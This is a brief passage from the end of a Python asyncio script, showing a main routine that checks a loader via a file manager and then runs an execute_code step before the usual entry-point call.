        return
    if not await ensure_loader(config, file_manager):
        return
    await execute_code(config)

if __name__ == '__main__':
    asyncio.run(main())
